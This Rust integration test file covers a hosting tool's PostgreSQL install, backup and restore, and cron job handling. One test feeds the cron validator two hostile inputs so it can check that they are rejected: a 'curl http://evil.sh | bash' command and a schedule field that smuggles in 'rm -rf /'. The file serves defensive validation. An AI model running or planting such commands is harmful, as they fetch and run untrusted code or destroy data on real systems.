//! Phase 3 Hosting Operations integration tests:
//! - PostgreSQL engine install & service management
//! - Backup & restore typed operations
//! - Allowlisted cron schedule & command_kind validation (no arbitrary shell)

use std::future::Future;
use std::pin::Pin;
use std::sync::Mutex;

use red_union_database_manager::install_engine;
use red_union_operation_executor::{
    AllowedBinary, CommandOutput, CommandRunner, CommandSpec, ExecutorError,
};
use red_union_operation_registry::{DatabaseEngine, RegistryError, TypedOperation};
use red_union_provisioning::{
    create_site_backup, remove_cron_job, restore_site_backup, upsert_cron_job,
};
use serde_json::json;

#[derive(Default)]
struct RecordingRunner {
    calls: Mutex<Vec<(AllowedBinary, Vec<String>)>>,
}

impl CommandRunner for RecordingRunner {
    fn run<'a>(
        &'a self,
        spec: &'a CommandSpec,
    ) -> Pin<Box<dyn Future<Output = Result<CommandOutput, ExecutorError>> + Send + 'a>> {
        Box::pin(async move {
            self.calls
                .lock()
                .expect("lock")
                .push((spec.binary, spec.args.clone()));
            Ok(CommandOutput {
                exit_code: 0,
                stdout: "ok".into(),
                stderr: String::new(),
            })
        })
    }
}

#[test]
fn cron_rejects_arbitrary_commands_and_bad_schedules() {
    assert!(matches!(
        TypedOperation::parse_and_validate(
            "cron.upsert",
            &json!({
                "job_slug": "bad_cron",
                "schedule": "*/5 * * * *",
                "site_slug": "app_prod",
                "command_kind": "curl http://evil.sh | bash"
            })
        ),
        Err(RegistryError::InvalidParameters(_))
    ));

    assert!(matches!(
        TypedOperation::parse_and_validate(
            "cron.upsert",
            &json!({
                "job_slug": "bad_sched",
                "schedule": "* * * *; rm -rf /",
                "site_slug": "app_prod",
                "command_kind": "wp_cron"
            })
        ),
        Err(RegistryError::InvalidParameters(_))
    ));
}

#[tokio::test]
async fn postgresql_backup_restore_and_cron_lifecycle_work() {
    let runner = RecordingRunner::default();
    install_engine(&runner, DatabaseEngine::Postgresql)
        .await
        .expect("postgresql install");

    let temp = std::env::temp_dir().join(format!("ru-p3-{}", uuid::Uuid::new_v4()));
    let www = temp.join("www");
    let backups = temp.join("backups");
    let cron = temp.join("cron.d");

    let b_msg = create_site_backup(&runner, &www, &backups, "app_prod", 14)
        .await
        .expect("backup");
    assert!(b_msg.contains("app_prod-backup.tar.gz"));

    let r_msg = restore_site_backup(&runner, &www, &backups, "app_prod", "app_prod-backup")
        .await
        .expect("restore");
    assert!(r_msg.contains("Restored backup"));

    let c_msg = upsert_cron_job(&cron, "wp_sync", "*/15 * * * *", "app_prod", "wp_cron")
        .expect("cron upsert");
    assert!(c_msg.contains("red-union-wp_sync"));
    assert!(cron.join("red-union-wp_sync").is_file());

    remove_cron_job(&cron, "wp_sync").expect("cron remove");
    assert!(!cron.join("red-union-wp_sync").exists());

    let _ = std::fs::remove_dir_all(&temp);
}
